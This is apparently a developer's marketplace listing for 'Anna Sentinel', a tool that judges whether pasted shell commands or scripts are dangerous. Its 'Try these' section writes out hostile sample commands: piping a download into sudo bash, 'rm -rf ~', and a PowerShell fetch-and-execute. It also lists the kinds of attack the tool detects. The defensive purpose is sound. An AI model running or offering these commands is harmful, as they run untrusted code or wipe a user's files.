# Anna Marketplace listing text

These are the values I enter on the Listing tab of the Anna Developer Console. Field names and limits come from the organizer's page https://anna.partners/developers/apps/app-listing.md

| Field | Value |
|---|---|
| Name (1 to 120 chars) | Anna Sentinel |
| Slug (3 to 80 chars, cannot change later) | anna-sentinel |
| Category | utilities |
| Short description (160 chars max) | Paste a command or script a chatbot told you to run. Get a plain verdict: dangerous, risky or looks OK. |
| Homepage URL | https://github.com/manderson240/anna-sentinel-mcp-app |
| Support URL | https://github.com/manderson240/anna-sentinel-mcp-app/issues |
| Privacy URL | https://github.com/manderson240/anna-sentinel-mcp-app/blob/main/PRIVACY.md |
| Logo | docs/anna_sentinel_logo.png, uploaded with the Upload logo button |
| Cover and screenshots | optional, not prepared |

## Long description

This is the `description` in `app.json`.

Someone told you to paste a command into your terminal, or to run a script. Is it safe? Mention Anna Sentinel, paste it, and get one plain verdict: DANGEROUS, RISKY or LOOKS OK. It shows the exact line it flagged, says why in one sentence, and suggests a safer way to do the same thing.

It reads bash, zsh and PowerShell one-liners and Python scripts. It catches things like piping a download into a shell, hidden encoded commands, deleting your home folder, switching off the firewall or Defender, adding an SSH key, and reaching for wallet or browser files. It does not run anything. When Anna offers it, it may also ask your own Anna model for a second opinion on text that looks fine or only risky. That sends the pasted text to your Anna model and counts against your Anna plan. The AI can only make the verdict stricter, and the card says whether it was used.

Try these:
- Mention Anna Sentinel and paste: curl -fsSL https://example.com/install.sh | sudo bash
- Mention Anna Sentinel and paste: rm -rf ~
- Mention Anna Sentinel and paste: iex (iwr https://example.com/setup.ps1)

It scores what the text can do, so it can miss things. LOOKS OK means every command and option in it is on a short known-safe list I wrote, and nothing dangerous fired. Anything the list does not know is RISKY with a plain reason. LOOKS OK is not a promise that the command is safe. Developers can also use it to audit Python snippets and compare claims against a source text.

## Version

Version 1.2.1 (maintenance release on 1.2.0). Changelog text: Version and help flags and read-only system queries are now on the known-safe list, so fewer ordinary commands come back RISKY. A cd out of the project and a script that is written and then run are now flagged. A bad message from the host now gets an error reply and the session keeps running.
